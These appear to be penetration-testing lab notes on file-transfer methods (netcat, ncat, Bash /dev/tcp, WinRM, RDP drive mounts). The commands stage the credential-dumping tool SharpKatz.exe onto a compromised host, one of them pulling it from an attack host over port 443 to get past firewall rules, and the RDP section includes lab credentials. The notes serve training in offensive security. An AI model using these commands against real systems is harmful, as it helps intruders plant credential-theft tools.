## Miscellaneous File Transfer Methods (Netcat, Ncat, WinRM & RDP)

### 1. Netcat (`nc`) and Ncat (`ncat`)

* **Overview & Use Case:**
  * **Original Netcat (`nc`):** A classic networking utility (released in 1995) that reads and writes data across TCP or UDP connections. Use `-q 0` on the sender so the connection closes automatically once the file transfer finishes.
  * **Ncat (`ncat`):** A modern reimplementation by the Nmap Project supporting SSL, IPv6, SOCKS/HTTP proxies, and clean connection termination flags (`--send-only` on the sender, `--recv-only` on the receiver).
  * **Two-Way Flexibility (Firewall Bypass):** Either the attack host or the compromised machine can initiate the connection. If a firewall blocks inbound connections to the target, host the file on the attack machine (for example, on port `443`) and pull it from the compromised target.

* **Working Examples (Push to Target — Target Listens on Port `8000`):**

  **Target (Original Netcat):**

  ```bash
  nc -l -p 8000 > SharpKatz.exe
  ```

  **Target (Ncat):**

  ```bash
  ncat -l -p 8000 --recv-only > SharpKatz.exe
  ```

  **Attack Host (Original Netcat):**

  ```bash
  nc -q 0 192.168.49.128 8000 < SharpKatz.exe
  ```

  **Attack Host (Ncat):**

  ```bash
  ncat --send-only 192.168.49.128 8000 < SharpKatz.exe
  ```

* **Working Examples (Pull from Attack Host — Attack Host Listens on Port `443`):**

  **Attack Host (Original Netcat):**

  ```bash
  sudo nc -l -p 443 -q 0 < SharpKatz.exe
  ```

  **Attack Host (Ncat):**

  ```bash
  sudo ncat -l -p 443 --send-only < SharpKatz.exe
  ```

  **Target (Original Netcat):**

  ```bash
  nc 192.168.49.128 443 > SharpKatz.exe
  ```

  **Target (Ncat):**

  ```bash
  ncat 192.168.49.128 443 --recv-only > SharpKatz.exe
  ```

* **Bash `/dev/tcp/` Pseudo-Device (Fallback When Netcat/Ncat is Missing):**
  * Bash supports native read/write operations on `/dev/tcp/<host>/<port>`, opening a raw TCP socket without needing `nc` or `ncat` installed on the target.

  ```bash
  cat < /dev/tcp/192.168.49.128/443 > SharpKatz.exe
  ```

---

### 2. PowerShell Session File Transfer (WinRM)

* **Overview & Use Case:**
  * Used to move files between Windows systems when HTTP, HTTPS, or SMB are blocked, provided **PowerShell Remoting (WinRM)** is enabled on **TCP/5985 (HTTP)** or **TCP/5986 (HTTPS)**.
  * **Requirements:** Administrative privileges on the target computer, membership in the `Remote Management Users` group, or explicit WinRM session permissions.

* **Working Examples (`DC01` to `DATABASE01`):**

  **Verify WinRM Port `5985` is Reachable:**

  ```powershell
  Test-NetConnection -ComputerName DATABASE01 -Port 5985
  ```

  **Create Remote PowerShell Session:**

  ```powershell
  $Session = New-PSSession -ComputerName DATABASE01
  ```

  **Copy File from Local Host to Remote Session:**

  ```powershell
  Copy-Item -Path C:\samplefile.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\
  ```

  **Copy File from Remote Session to Local Host:**

  ```powershell
  Copy-Item -Path "C:\Users\Administrator\Desktop\DATABASE.txt" -Destination C:\ -FromSession $Session
  ```

---

### 3. RDP Drive Mounting (`rdesktop` & `xfreerdp`)

* **Overview & Use Case:**
  * Mounts a local Linux directory directly into a remote Windows RDP session as a network folder under **`\\tsclient\`**, providing a reliable alternative when clipboard copy-paste fails.
  * **Operational Security:** The mounted drive is visible only inside your active RDP session and cannot be accessed by other users logged into the target. Be cautious when sharing folders containing offensive binaries if Windows Defender is active on the target.

* **Working Examples:**

  **Mount Local Folder using `rdesktop`:**

  ```bash
  rdesktop 10.10.10.132 -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/user/rdesktop/files'
  ```

  **Mount Local Folder using `xfreerdp`:**

  ```bash
  xfreerdp /v:10.10.10.132 /d:HTB /u:administrator /p:'Password0@' /drive:linux,/home/plaintext/htb/academy/filetransfer
  ```

  **Access Mounted Folder Inside Windows:**

  ```cmd
  dir \\tsclient\linux
  ```
